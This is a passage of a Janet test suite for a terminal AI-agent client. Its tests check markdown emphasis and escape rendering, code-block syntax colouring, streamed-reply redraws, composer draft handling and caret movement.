             `Activate it with .\.venv\Scripts\activate, then edit src\.env and packages\_internal\x.py.`
             `Delete C:\Program Files\Foo\*.dll and dir src\*.ts.` `C:\Program Files\_x, ..\_y and "C:\\Users\\me"`
             `Run Set-Location ..\.github, then ..\..\_shared\setup.ps1`
             # Patterns and what a shell reads.
             `The regex ^\d+\.\d+$ matches 1.5. Run grep "foo\|bar" f and grep '\.js$' f; nginx has location ~ \.php$.`
             `Use re.sub(r'\*\*(.+?)\*\*', r'<b>\1</b>', s) and path.replace("\\", "/").`
             `sed 's/\//_/g' f swaps slashes, find . \( -name a -o -name b \) lists both, echo \$HOME and date +\%Y`
             # Formulas.
             `The optimal policy $\pi^*$ and the value $V^*$ satisfy it. Let $x^*$ be optimal and $f^*(y)$ its conjugate.`
             "The conjugate transpose is $A^*$, and $B^*$ is its dual." "foo*bar*baz, w*h*d and width*height*depth" "a**b**c, `x`*2 and 3*`y`"
             # Wildcards, cron lines, pointers and arguments.
             "Redact *_KEY and *_SECRET, and keep AWS_* and GCP_*." "Allow *.example.com, *.cdn.net and api.*.internal."
             `Schedules: "*/10 * * * *" and "*/20 * * * *". Set it to '*/5 * * * *' (or '*/15 * * * *').`
             "LIKE '*foo' or 'bar*', f(*args) and g(x*), int *p = (int*)q" "f(**kw) and x**n" "card ****1234 and ****5678"
             # Names.
             "Move the test into __tests__ and the stub into __mocks__; PHP has __DIR__ and __CLASS__, C has __VA_ARGS__ and __GNUC__."
             "Jest reads __snapshots__ and __fixtures__; Next.js has __NEXT_DATA__."
             "The **/api/users/** and **/admin/** endpoints, **/var/log/** and **/src/generated/**"]
    (def want (string/replace-all "`" "" src))
    (check (deep= [want] (drawn src)) (string/format "%q" (drawn src))))
  (each [src & want] [["**/api/v1/users**, **/help:** and **/etc/hosts** x" "/api/v1/users, /help: and /etc/hosts x" "/api/v1/users" "/help:" "/etc/hosts"]
                      ["*Hamlet*'s *one*, l'*état d'or*<br>*x*" "Hamlet's one, l'état d'or\nx" "Hamlet" "one" "état d'or" "x"]
                      ["**1) First** ~~old~~ **\"q\"** **--flag** **.env**" "1) First old \"q\" --flag .env" "1) First" "old" "\"q\"" "--flag" ".env"]
                      ["*see 'foo*' here* and **Compute x**n first** y" "see 'foo*' here and Compute x**n first y" "see 'foo*' here" "Compute x**n first"]
                      ["使用**加粗**，然后**b**。" "使用加粗，然后b。" "加粗" "b"]
                      ["\\- x\n2\\) y \\*no\\* \\_\\_init\\_\\_ \\`t\\` C\\#" "- x\n2) y *no* __init__ `t` C#"]]
    (def got (drawn (string/replace-all "<br>" "\n" src)))
    (check (deep= (tuple ;want) got) (string/format "%s: %q" src got))))

(deftest "markdown: a star's backslash in a shell pattern, and the brackets of a call with no arguments, stay on screen"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src [`Use sed 's/\*/_/g' file, then grep '^\*' notes.md. Run find . -name \*.py | xargs wc.` `grep ^\* f and awk "/\*/" f, grep -r x --include=\*.py`
             "The class has a [Symbol.iterator]() method." "async *[Symbol.asyncIterator]() { yield 1; } and [key]()"]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (each [src want] [[`\*no\* \_x\_ and/\*or\* V^\*` "*no* _x_ and/*or* V^*"] ["[text](#anchor) and [x](https://a.b)" "text and x"]]
    (check (deep= @[want] (shown src)) (string/format "%s: %q" src (shown src)))))

(deftest "markdown: a bold answer letter and a bold route or folder with a blank in it are bold, a pattern and a call as written"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(or ($ :bold) ($ :italic) ($ :strike)) spans))])
  (each [src & want]
    [["**A)** London **b)** Paris, *a)* and **iv)** x" "A) London b) Paris, a) and iv) x" "A)" "b)" "a)" "iv)"]
     ["**GET /users/** lists, **DELETE /users/{id}/**, **Note:** x" "GET /users/ lists, DELETE /users/{id}/, Note: x" "GET " "/users/" "DELETE /users/{id}/" "Note:"]
     ["**src/ and tests/** hold it" "src/ and tests/ hold it" "src/ and tests/"]
     ["**Exclude src/** and test/** from it** x" "Exclude src/** and test/** from it x" "Exclude src/** and test/** from it"]]
    (check (deep= (tuple ;want) (drawn src)) (string/format "%s: %q" src (drawn src))))
  (each src ["f(*a) and g(b*)" "free(*a); see b* too" "src/** or test/**" "src/**、test/**" "**/dist/**"]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src)))))

(deftest "markdown: a struck bold price, italics beside a / or a (, and an italic credit lose no style"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(or ($ :bold) ($ :italic) ($ :strike)) spans))])
  (each [src & want]
    [["~~**Old: $20**~~ **$10** ~~*x*~~" "Old: $20 $10 x" "Old: $20" "$10" "x"]
     ["*in*/*out*, *a b*/*c d*/*e* and *x*|*y*" "in/out, a b/c d/e and x|y" "in" "out" "a b" "c d" "e" "x" "y"]
     ["*f*(*x*) = *x*² is 2*x*" "f(x) = x² is 2*x*" "f" "x" "x"]
     ["\"To be.\" *- William Shakespeare*" "\"To be.\" - William Shakespeare" "- William Shakespeare"]
     ["*~5 min* and *-- Ann*" "~5 min and -- Ann" "~5 min" "-- Ann"]]
    (check (deep= (tuple ;want) (drawn src)) (string/format "%s: %q" src (drawn src))))
  (check (get-in (filter |($ :strike) (md/inline-spans "~~**$20**~~" 0)) [0 :bold]) "both bold and struck")
  (each src ["~~/x and **/*.js" "* - x and a *-b* c" "/etc/*/*.conf, src/*/x and count(*)" "/etc/*foo*/*bar* and *foo*/*bar*.js"
             "lib*/*foo and bin*/*bar"]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src)))))

(deftest "markdown: a code block's colours keep to its language, and a comment or a docstring its own over its lines"
  (defn runs [lang src tone]
    # The text drawn in TONE on each line of a LANG fence of SRC.
    (seq [l :in (array/slice (md/markdown-llines (string "```" lang "\n" src "\n```") :width 120) 1 -2)]
      (seq [s :in (l :spans) :when (= tone (s :tone))] (string/slice (l :text) (s :start) (s :end)))))
  (defn check-runs [lang src tone want] (check (deep= want (runs lang src tone)) (string/format "%s %q: %q" lang tone (runs lang src tone))))
  (def sh "npm install @acme/ui-module-name && git switch new-class\nnpm i really-long-package-name \\\n  --save-dev x # new\nfor x in a; do cd /x; done")
  (check-runs "bash" sh :syntax-keyword @[@[] @[] @[] @["for" "do" "done"]])
  (check-runs "sh" sh :syntax-command @[@["npm" "git"] @["npm"] @[] @["cd"]])
  (check-runs "zsh" sh :syntax-flag @[@[] @[] @["--save-dev"] @[]])
  (check-runs "rust" "fn longest<'a>(x: &'a str, y: &'a str) -> &'a str { x }\nlet c = ['x', '\\n', '\"', 'é'];" :syntax-string
              @[@[] @["'x'" "'\\n'" "'\"'" "'é'"]])
  (def js "/**\n * Don't use this class for new code: it isn't safe.\n\n */ const x = 'it\\'s';\nlet y = 'a' // don't")
  (check-runs "js" js :syntax-comment @[@["/**"] @[" * Don't use this class for new code: it isn't safe."] @[] @[" */"] @["// don't"]])
  (check-runs "js" js :syntax-string @[@[] @[] @[] @["'it\\'s'"] @["'a'"]])
  (check-runs "js" js :syntax-keyword @[@[] @[] @[] @["const"] @["let"]])
  (def yaml "name: Don't run  # a comment\npath: dist/*\nclass: 'new' \"x\" true")
  (check-runs "yaml" yaml :syntax-comment @[@["# a comment"] @[] @[]])
  (check-runs "yaml" yaml :syntax-string @[@[] @[] @["'new'" "\"x\""]])
  (check-runs "yaml" yaml :syntax-keyword @[@[] @[] @[]])
  (def py "def f(x):\n    \"\"\"Don't use this\n    class\"\"\"\n    return f'a' + rb'x'")
  (check-runs "python" py :syntax-string @[@[] @["\"\"\"Don't use this"] @["    class\"\"\""] @["'a'" "'x'"]])
  (check-runs "python" py :syntax-keyword @[@["def"] @[] @[] @["return"]])
  (check-runs "lisp" "(let-values '(a b) 'c)" :syntax-string @[@[]])
  # What one block leaves open ends with it.
  (def two (md/markdown-llines "```js\n/* a\n```\n\n```js\nlet x\n```" :width 60))
  (check (deep= @[:syntax-keyword] (map |($ :tone) ((find |(= "let x" ($ :text)) two) :spans))) "the next one starts afresh"))

(deftest "markdown: a code block reads its language's own comments, urls, templates, here-documents and capitals"
  (defn runs [lang src tone]
    # The text drawn in TONE on each line of a LANG fence of SRC.
    (seq [l :in (array/slice (md/markdown-llines (string "```" lang "\n" src "\n```") :width 120) 1 -2)]
      (seq [s :in (l :spans) :when (= tone (s :tone))] (string/slice (l :text) (s :start) (s :end)))))
  (defn check-runs [lang src tone want] (check (deep= want (runs lang src tone)) (string/format "%s %q: %q" lang tone (runs lang src tone))))
  (each lang ["clojure" "lisp" "scheme" "elisp"]
    (check-runs lang "(defn f [x] ; add one for the class\n  `(let ,x) \"a;b\")" :syntax-comment @[@["; add one for the class"] @[]])
    (check-runs lang "(defn f [x] ; add one for the class\n  `(let ,x) \"a;b\")" :syntax-keyword @[@[] @["let"]]))
  (check-runs "clojure" `(split s \;) (http//x)` :syntax-comment @[@[]])
  (def css "a { background: url(http://x.y/z.png) no-repeat; color: #fff; } /* b */")
  (each lang ["css" "scss"]
    (check-runs lang css :syntax-comment @[@["/* b */"]])
    (check-runs lang css :syntax-string @[@["http://x.y/z.png"]]))
  (check-runs "css" "a { b: url('//c') }" :syntax-string @[@["'//c'"]])
  (check-runs "scss" "$a: 1; // for all" :syntax-comment @[@["// for all"]])
  (def js "let a = `one \\` for\ntwo class ${b}`; const c = 1;\nlet d = `x`; // new")
  (each lang ["js" "ts" "tsx"]
    (check-runs lang js :syntax-string @[@["`one \\` for"] @["two class ${b}`"] @["`x`"]])
    (check-runs lang js :syntax-keyword @[@["let"] @["const"] @["let"]]))
  (check-runs "go" "x := `C:\\`\ny := `if\nfor` + 1" :syntax-string @[@["`C:\\`"] @["`if"] @["for`"]])
  (def php "$a = 1; # for each class\n#[Route('/x')]\n$b = 2; // new\n$c = 3; /* if */")
  (check-runs "php" php :syntax-comment @[@["# for each class"] @[] @["// new"] @["/* if */"]])
  (def here "cat <<'EOF' > a.txt\nit's for you\n  EOF\n\nEOF\ncat <<-END | sort\n\tdone $x\n\tEND\ncat <<A <<\"B C\"\nif\nA\nfi\nB C\nls")
  (check-runs "bash" here :syntax-command @[@["cat"] @[] @[] @[] @[] @["cat" "sort"] @[] @[] @["cat"] @[] @[] @[] @[] @["ls"]])
  (check-runs "bash" here :syntax-string @[@["'EOF'"] @[] @[] @[] @[] @[] @[] @[] @["\"B C\""] @[] @[] @[] @[] @[]])
  (check-runs "bash" here :syntax-keyword (array/new-filled 14 @[]))
  # A here-string, a shift and a line gone on with a \ take no lines after them.
  (check-runs "bash" "grep x <<<word\nls\necho $((a << b))\nls\ncat <<E \\\n  -n\nif\nE\nls" :syntax-command
              @[@["grep"] @["ls"] @["echo" "a"] @["ls"] @["cat"] @[] @[] @[] @["ls"]])
  # A command drawn whole, its lines in one text, reads the same.
  (check (deep= @["cat" "ls"] (seq [s :in (md/command-token-spans "cat <<EOF\nit's for\nEOF\nls") :when (= :syntax-command (s :tone))]
                                (string/slice "cat <<EOF\nit's for\nEOF\nls" (s :start) (s :end))))
         "a shell call's here-document")
  (def sql "SELECT id FROM users WHERE a IS NULL -- for all\nselect id from users where a is null")
  (check-runs "sql" sql :syntax-keyword @[@["SELECT" "FROM" "WHERE" "IS"] @["select" "from" "where" "is"]])
  (check-runs "sql" sql :syntax-constant @[@["NULL"] @["null"]])
  (check-runs "c" "Class SELECT" :syntax-keyword @[@[]]))

(deftest "transcript: an arriving reply is drawn at every delta as a redraw of the whole of it"
  # A delta reads the reply again from its last settled place only; what
  # it draws must be what the whole text draws, wherever the text is cut.
  (def reply (string/join
               ["# Title" "" "A **lead** line, *soft" "wrapped* over [two](https://example.com/a)" "lines, 👩‍💻 and 日本." ""
                "Setext" "======" "" "1. first" "2. second" "   more of it" "" "   ```janet" "   (def x 1)" "" "(at the margin)" "   ```" ""
                "   - inner **bold" "     over a line**" "" "10. tenth" "" "- one" "- two | piped" "* three" "  1. deep" "+ four" "" "    indented" ""
                "| a | b |" "|---|---|" "| `x` | a long cell that wraps in a narrow window |" "- not a | row" "- last" "" "| only |" "|:--|" "| one |" "- item" ""
                "> quoted" "> - in a quote" ">" "> ```" "> code" "" "after" "```diff" "-old" "" "- not a list" "+new" "```" "- a list" "```" "" "broken<br>here" "and **on<br>" "it** goes" "" "after it" "" "    x = w*h" "" "      print(__name__)" "" "- x" "" "      in it" "" "  of x" "" "- x<br>y" "- z<br>" "" "9. nine<br>more" "10. ten" ""
                 "1. ```sh" "   ls" "   ```" "2. next" "" "3. ### in *an" "   item*" "   ## and under" "   - of it" "" "     | f | g |" "     |---|---|" "     | -a | 2**10 |" ""
                 "     > never **run" "     > this** f.__init__()" "     > ```" "     > C:\\a\\.b" "" "- [x] # done" "" "    in it" "" "> ## q" ">" ">     w*h" "" "- a" "  > - q" "  > | t | u |" "  > |---|---|" "  > | 1 | 2 | 3 |" "" "  b &mdash; c" ""
                 "> | v | w |" "> |---|---|" "> | 3*4*5 | y |" "- after a quote" "    - deep" "        - deeper" "            - deepest" "" "```npm i``` and *" ""
                 "Skip **/dist/** and `\"**/*.ts\"`, \"src/**\", or **/usr/bin/**," "handlers[name](event), [this](int x) {} and see[it](a/b.md); __init__ or" "\"__main__\", π*r*r and σ*x +" "μ*y, \\\\wsl$\\Ub or %TEMP%\\.a" ""
                 "Keep *_KEY and AWS_*, $V^*$ and *of" "two* w*h*d; **Note:**text and/**or** __tests__ is __in" "bold__. C:\\Program Files\\_x" "1\\. src\\*.ts, ^\\d+\\.\\d$ \\*no\\*" ""
                 "```js" "/* Don't" "" "- new" " isn't */ let a = 'b'" "```" "" "- ```bash" "  npm i \\" "    --x" "  ```" "" "```py" "\"\"\"doc" "" "class" "\"\"\"" "```" ""
                 "```" "never closed" "" "text"]
               "\n"))
  (def old-profile (theme/effective-color-profile))
  (defer (theme/set-color-profile! old-profile)
    (theme/set-color-profile! :truecolor)
    (each [kind width step] [[:text 100 5] [:text 44 13] [:reasoning 60 11]]
      (defn row-of [text rev] @{:kind kind :role "assistant" :turn-id "t" :at-ms 0 :text text :text-rev rev})
      (def detail (lay/scope :detail))
      (put lay/scope :detail :developer)
      (defer (put lay/scope :detail detail)
        (def row (row-of @"" 0))
        (defn drawn [r] (def b (lay/row-display-block r :width width)) [(b :lines) (b :plain-lines) (b :facts)])
        (defn same? [note]
          (def [_ got] (drawn row))
          (def whole (row-of (string (row :text)) 0))
          (put whole :hydrated (row :hydrated))
          (check (deep= (drawn row) (drawn whole))
                 (string/format "%s at %d of %d columns: %q" note (length (row :text)) width (take 3 (reverse got)))))
        (var at 0)
        (while (< at (length reply))
          (def to (min (length reply) (+ at step)))
          (buffer/push (row :text) (string/slice reply at to))
          (put row :text-rev (inc (row :text-rev)))
          (set at to)
          (same? "arriving"))
        (put row :hydrated true)
        (put row :text (string reply))
        (same? "done")
        # A reset starts the text over.
        (put row :hydrated nil)
        (put row :text @"- other words")
        (put row :text-rev (inc (row :text-rev)))
        (same? "started over")))))

(deftest "transcript: a delta of a long reply lays out its new lines only"
  (def step "1. **Step** reads `a/b.py` with care.\n\n   ```python\n   def step(rows):\n       return rows\n   ```\n\n   - A bullet of it.\n\n")
  (each [name reply] [["steps" (string/repeat step 160)]
                      ["a tight list" (string/repeat "- The **first** bullet says `what` comes of it.\n" 400)]
                      ["one code block" (string "```python\n" (string/repeat "def step(rows):\n    return rows\n\n" 500))]]
    (def row @{:kind :text :role "assistant" :at-ms 0 :text (buffer reply) :text-rev 0})
    (defn llines [] (lay/row-markdown-llines row (row :text) :width 100))
    (def before (llines))
    (buffer/push (row :text) "and more")
    (put row :text-rev 1)
    (def after (llines))
    (def again (count (fn [[a b]] (not= a b)) (map tuple before after)))
    (check (> (length before) 300) (string name ": a long reply"))
    (check (<= again 2) (string/format "%s: %d of %d lines made again for one delta" name again (length before)))))

(deftest "app: the frame clock rests after a slow frame, so waiting keys go before the next one"
  # A frame of 150 ms made the next tick due the moment it was drawn: a
  # key pressed meanwhile waited for a second frame.
  (defn busy [seconds] (def end (+ (os/clock :monotonic) seconds)) (while (< (os/clock :monotonic) end)))
  (defn gaps [cost]
    (def out @[])
    (var ended nil)
    (app/frame-clock |(< (length out) 3)
                     (fn [] (when ended (array/push out (- (os/clock :monotonic) ended)))
                       # The frame is drawn by the loop, after the tick is posted.
                       (ev/go (fn [] (busy cost) (set ended (os/clock :monotonic))))))
    out)
  (check (all |(> $ 0.08) (gaps 0.15)) "a slow frame is followed by a rest about as long")
  (check (some |(< $ 0.08) (gaps 0.001)) "a quick one by the clock's own period"))

(deftest "a stop never joins the refused command kept in the composer to the prompts it gives back"
  (defn stopped [draft & rows]
    (def model (m/make-model :session-id "s-1"))
    (frame/update model (msg/window-size 100 30))
    (put model :turn-in-flight "t-1")
    (each [text id steer] rows (ig/ingest-pending-input-fact (model :state) text :prompt-id id :steer steer))
    (if (string/has-prefix? "/" draft)
      (composer/refuse-line model draft (string "A turn is running: Esc stops it, then " draft) :while-turn true)
      (history/replace-composer-text model draft))
    (frame/interrupt-turn model)
    (def before (get-in model [:composer-status :text]))
    (frame/fold-event model @{"type" "turn.cancelled" "payload" @{} "metadata" @{"turn_id" "t-1" "occurred_at" "2026-12-11T00:00:00Z"}})
    [model (editor/value (model :editor)) (get-in model [:composer-status :text]) before])
  (def [model value said before] (stopped "/undo" ["say q1" "q-1" false]))
  (check (= "say q1" value) (string/format "the queued prompt alone: %q" value))
  (check (= "1 queued prompt back in the composer: Enter sends · /undo was not run" said before) (string/format "%q %q" before said))
  (editor/reset (model :editor))
  (frame/update model (msg/key :up))
  (check (= "/undo" (editor/value (model :editor))) "Up brings the command back")
  (def [_ value said] (stopped "/evict 1" ["and kiwi" "s-1" true]))
  (check (= "and kiwi" value) (string/format "the steer alone: %q" value))
  (check (= "What you added as it ran was not sent: it is back in the composer · /evict was not run" said) said)
  (def [_ value said] (stopped "/undo" ["and kiwi" "s-1" true] ["say q1" "q-1" false]))
  (check (= "and kiwi\n\nsay q1" value) (string/format "both, without it: %q" value))
  (check (= "1 queued prompt and what you added as it ran are back in the composer: Enter sends · /undo was not run" said) said)
  # A path, a `//' line and plain words are prompts: joined as before.
  (each draft ["a draft" "//undo is what I typed" "/etc/hosts explain this"]
    (def model (m/make-model :session-id "s-1"))
    (frame/update model (msg/window-size 100 30))
    (put model :turn-in-flight "t-1")
    (ig/ingest-pending-input-fact (model :state) "say q1" :prompt-id "q-1")
    (history/replace-composer-text model draft)
    (frame/interrupt-turn model)
    (check (= (string "say q1\n\n" draft) (editor/value (model :editor))) (editor/value (model :editor)))))

(deftest "a note under a draft that fills the composer never hides the caret's row: the draft scrolls, and says so"
  (each height [24 25 26 30]
    (def cap (m/composer-max-rows height))
    (each n [(dec cap) cap (inc cap) (+ 3 cap)]
      (def model (m/make-model :session-id "s-1"))
      (frame/update model (msg/window-size 80 height))
      (ig/ingest-submitted-prompt (model :state) "hi" :prompt-id "c-1")
      (history/replace-composer-text model (string/join (seq [i :range [1 (inc n)]] (string "row " i " of it")) "\n"))
      (composer/show-status model "2 queued prompts back in the composer: Enter sends" :held true)
      (frame/render-state model)
      (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
      (def said (string/format "80x%d, %d rows: %q" height n rows))
      (def at (find-index |(string/find (string "row " n " of it") $) rows))
      (check at (string "the last row is drawn: " said))
      (check (and at (string/find "2 queued prompts back" (get rows (inc at) ""))) (string "the note under it: " said))
      (check (= at (get (model :parked-cursor) 1)) (string/format "the caret on that row, not in the note: %q %s" (model :parked-cursor) said))
      (def hidden (- n (dec cap)))
      (check (= (pos? hidden) (truthy? (find |(string/find (string "+" hidden " line" (if (= 1 hidden) "" "s") " above") $) rows)))
             (string "what is out of view is counted: " said))
      # The note gone, the draft has its row back.
      (composer/show-status model nil)
      (frame/render-state model)
      (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
      (check (>= (count |(string/find " of it" $) rows) (min n cap)) (string/format "whole again: %q" rows)))))

(deftest "frame: a prompt sent before the turn ahead of it shows as running keeps its row, as a queued prompt's, once the organism queues it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (editor/insert (model :editor) "then this")
  (frame/update model (msg/key :enter))
  (def id (model :pending-command-id))
  (check id "sent as a turn's prompt")
  (frame/update model @{:type :gateway-frame :frame {"payload" {"type" "gateway_turn_command_result"
                                                                "result" {"status" "queued" "command" "start_turn" "command_id" id}}}})
  (def rows (filter |(= "then this" ($ :text)) (ig/transcript-rows (model :state))))
  (check (= 1 (length rows)) (string/format "one row: %j" (map |($ :kind) rows)))
  (check (deep= [:pending-input id] [(get-in rows [0 :kind]) (get-in rows [0 :prompt-id])]) "a queued prompt's, taken back by Up under its id"))

(deftest "a composer holding only blanks is no draft: the quit asks nothing, and none is kept, stashed or put back"
  (def path (util/path-join (os/getenv "NODECODE_HOME") "drafts-blank"))
  (defn shell [] (def model (m/make-model :session-id "s-1")) (frame/update model (msg/window-size 100 30)) model)
  (def quit (msg/key "q" :mod msg/mod-ctrl))
  (def model (shell))
  (editor/insert (model :editor) "  ")
  (def [_ cmd] (frame/update model quit))
  (check cmd "one Ctrl+Q quits over blanks")
  (check (not (string/find "draft" (get-in model [:composer-status :text] ""))) "and no draft is spoken of")
  (put model :turn-in-flight "t-1")
  (def [_ held] (frame/update model quit))
  (check (nil? held) "a running turn is still asked about")
  (check (string/find "A turn is running" (get-in model [:composer-status :text] "")) (get-in model [:composer-status :text] ""))
  (def model (shell))
  (editor/insert (model :editor) "words")
  (def [_ held] (frame/update model quit))
  (check (nil? held) "a draft of words asks for the second press")
  (check (string/find "your draft is kept in history" (get-in model [:composer-status :text] "")) "and says it is kept")
  (prompt-stash/set-drafts-path! path)
  (def model (shell))
  (editor/insert (model :editor) " \n ")
  (check (not (prompt-stash/save-kept-drafts model "s-1")) "nothing is said kept")
  (check (nil? (os/stat path)) "nor written")
  (prompt-stash/switch-draft model "s-1" "s-2")
  (check (empty? (model :prompt-stashes)) "a switch stashes none")
  (check (= "" (editor/value (model :editor))) "and leaves the composer empty")
  # One an earlier shell kept goes: its session is listed by no blank draft.
  (spit path (json/encode {"s-9" {"text" " " "row" 0 "col" 1}}))
  (prompt-stash/load-kept-drafts model "s-2")
  (check (nil? (get (model :prompt-stashes) "s-9")) "a blank one left before is dropped")
  (prompt-stash/set-drafts-path! nil))

(deftest "a tab in a prompt stands at 4-column stops, in the composer and once sent"
  (def pasted "func main() {\n\tif x {\n\t\tfmt.Println(\"a\tb\") @a.go\n\t}\n    four\n}")
  (def drawn @["func main() {" "    if x {" "        fmt.Println(\"a  b\") @a.go" "    }" "    four" "}"])
  (def model (m/make-model :session-id "s-tab"))
  (frame/update model (msg/window-size 80 36))
  (def ed (model :editor))
  (put ed :max-height 0)
  (editor/insert ed pasted)
  (check (deep= drawn (map string (editor/visible-lines ed))) (string/format "the draft: %q" (editor/visible-lines ed)))
  (check (= pasted (editor/value ed)) "the text itself keeps its tabs")
  (def spans ((composer/draft-token-spans ed) 2))
  (check (= "@a.go" (string/slice (drawn 2) ;(array/slice (first spans) 0 2))) (string/format "a token's colour stands on its drawn bytes: %q" spans))
  # The caret, a click and a mark count the drawn columns.
  (put ed :row 2)
  (each [col x] [[0 0] [1 4] [2 8] [16 22] [17 24]]
    (put ed :col col)
    (check (deep= [x 2] (editor/cursor-screen-position ed)) (string/format "byte %d's caret: %q" col (editor/cursor-screen-position ed)))
    (check (deep= [2 col] (editor/position-at ed x 2)) (string/format "a click at column %d: %q" x (editor/position-at ed x 2))))
  (check (deep= [2 1] (editor/position-at ed 6 2)) "a click inside a tab lands before it")
  (editor/select ed [2 1] [2 2])
  (check (deep= @[[2 4 7]] (editor/visible-marks ed)) (string/format "a marked tab: %q" (editor/visible-marks ed)))
  # A wrapped row never draws past its width.
  (def narrow (editor/make-editor :width 13))
  (editor/insert narrow "\tab\tcd ef\tgh ij\t\tkl mnopqrstuvw\txyz")
  (def rows (editor/visible-lines narrow))
  (check (all |(<= (uitext/display-width $) 13) rows) (string/format "%q" rows))
  (check (= (editor/value narrow) (string/join (map (fn [[_ s e]] (string/slice (editor/value narrow) s e)) (editor/visual-rows narrow)) ""))
         "no byte lost between the rows")
  (def card (map |(string ($ :text)) (lay/row-llines (ig/make-row {:kind :text :role "user" :text pasted}) 60)))
  (check (deep= drawn card) (string/format "the sent prompt: %q" card)))

(deftest "markdown: in a jsx or tsx block the words between tags are the page's own, not the language's"
  (defn words [lang src]
    # Per line, the words drawn as a keyword, a type, a call or a string.
    (seq [l :in (array/slice (md/markdown-llines (string "```" lang "\n" src "\n```") :width 120) 1 -2)]
      (seq [s :in (l :spans) :when (index-of (s :tone) [:syntax-keyword :syntax-type :syntax-function :syntax-string :syntax-comment :syntax-constant])]
        (string/slice (l :text) (s :start) (s :end)))))
  (each lang ["jsx" "tsx"]
    (each [src want]
      [["return (\n  <p>Click here to return the item for this class if it is new.</p>\n);" @[@["return"] @[] @[]]]
       ["if (a > b) return c;\nif (a <b && c) return d;\nfor (i = 0; i <n; i++) return this;" @[@["if" "return"] @["if" "return"] @["for" "return" "this"]]]
       # Over lines, through braces, a tag's own lines and an element inside.
       ["<div\n  title=\"for new\"\n  on={() => { return a }}\n>\n  for new, don't // if\n  {ok && <b>this</b>} for {new Map()} in\n  <br/><p>new -> if</p>\n</div>\nreturn null;"
        @[@[] @["\"for new\""] @["return"] @[] @[] @["new" "Map"] @[] @[] @["return" "null"]]]
       ["const a = <>for</>; return this;" @[@["const" "return" "this"]]]
       ["const a: Array<string> = new Map<string, Foo>(); return a;" @[@["const" "Array" "string" "new" "Map" "string" "Foo" "return"]]]
       ["const f = <T,>(x: T) => { return x };\nconst g = <T extends Foo>(x: T) => { return x };\ntype F = <T>(x: T) => Foo;\nreturn f;"
        @[@["const" "T" "T" "return"] @["const" "T" "extends" "Foo" "T" "return"] @["type" "F" "T" "T" "Foo"] @["return"]]]]
      (check (deep= want (words lang src)) (string/format "%s %q: %q" lang src (words lang src)))))
  (check (deep= @[@["for" "new"]] (words "js" "a <b> for new")) "plain js has no elements"))

(deftest "a reply's long table or one long line is laid out in a moment"
  (defn rows [n line] (string "| Key | Value |\n|---|---|\n" (string/join (seq [i :range [0 n]] (string "| key" i " | " (line i) " |")) "\n")))
  (each [name reply most]
    [["1000 rows" (rows 1000 |(string "a b c d e f g h i j k l m n o p " $)) 1.5]
     ["a 140 KB line" (string "```json\n{" (string/join (seq [i :range [0 4800]] (string "\"key" i "\":{\"a\":" i ",\"b\":\"text\"}")) ",") "}\n```") 2.5]]
    (def st (ig/make-state))
    (ig/ingest-message-fact st "assistant" reply :turn-id "t1")
    (def started (os/clock :cputime))
    (def [_ plains] (lay/transcript-line-table (lay/project-state st :width 86)))
    (def took (- (os/clock :cputime) started))
    (check (< took most) (string/format "%s: laid out in %.2fs of processor time" name took))
    (check (> (length plains) 900) (string/format "%s: %d rows" name (length plains)))))

(deftest "markdown: italics and bold right before a citation or an ordinal's ending are styled, their stars gone"
  (each [src shown styled]
    [["the *n*th item and the *i*th row" "the nth item and the ith row" ["n" "i"]]
     ["As shown by *Smith et al.*[1] and *Jones*[^2], this *matters*¹ a lot." "As shown by Smith et al.[1] and Jones[^2], this matters¹ a lot."
      ["Smith et al." "Jones" "matters"]]
     # The star after it is a note's own: the citation's name never pairs with it.
     ["See *Smith et al.*[1], p < 0.05*, *p < 0.05, **p < 0.01" "See Smith et al.[1], p < 0.05*, *p < 0.05, **p < 0.01" ["Smith et al."]]
     ["*the guide*(2020) and *a book*[12, 13]" "the guide(2020) and a book[12, 13]" ["the guide" "a book"]]
     ["**Smith et al.**[1] and **n**th" "Smith et al.[1] and nth" ["Smith et al." "n"]]
     ["foo*bar*baz, a*b*c, p[*i][j], p[*i][*j], f(*a)[1], g(b*)[2]" "foo*bar*baz, a*b*c, p[*i][j], p[*i][*j], f(*a)[1], g(b*)[2]" []]
     ["x = *p*[i] and *n*their" "x = *p*[i] and *n*their" []]]
    (def l (first (md/markdown-llines src)))
    (check (= shown (lay/shown-text l)) (string/format "%s: %s" src (lay/shown-text l)))
    (def runs (seq [s :in (l :spans) :when (and (not (s :hidden)) (or (s :italic) (s :bold)))] (string/slice (l :text) (s :start) (s :end))))
    (check (deep= styled (tuple ;runs)) (string/format "%s: %j" src runs))))

(deftest "Up and Down never leave the caret between a letter and its mark"
  (def e (ed-make "e\u0301ab\nabcde"))
  (for col 0 6
    (put e :row 1) (put e :col col)
    (ed-key e :up)
    (check (= 0 (e :row)) "one row up")
    (check (index-of (e :col) [0 3 4 5]) (string "from column " col ": byte " (e :col)))))

(deftest "standard view: an answer a prompt was added after stays on screen; nothing is called a thought but one"
  (def state (ig/make-state))
  (defn answer [text] (ig/ingest-message-fact state "assistant" text :turn-id "t1"))
  (defn call [id] (ig/ingest-tool-call-fact state id "eval" {"code" "(print 1)"} :turn-id "t1")
    (ig/ingest-tool-result-fact state id "eval" "1" :turn-id "t1"))
  (defn shown [] (string/join (mapcat |($ :plain-lines) (lay/project-state state :width 80)) "\n"))
  (def was (lay/scope :detail))
  (put lay/scope :detail :standard)
  (ig/ingest-message-fact state "user" "What is a monad?" :turn-id "t1")
  (answer "A monad is a monoid.")
  (ig/ingest-message-fact state "user" "and a functor?" :turn-id "t1" :steer true)
  (answer "A functor maps.")
  (def both (shown))
  (check (and (string/find "A monad is a monoid." both) (string/find "A functor maps." both)) both)
  (check (< (string/find "A monad is" both) (string/find "and a functor?" both)) "each under its own question")
  (check (not (string/find "Thought" both)) both)
  # Words that led to calls are the work's, whatever is added after it.
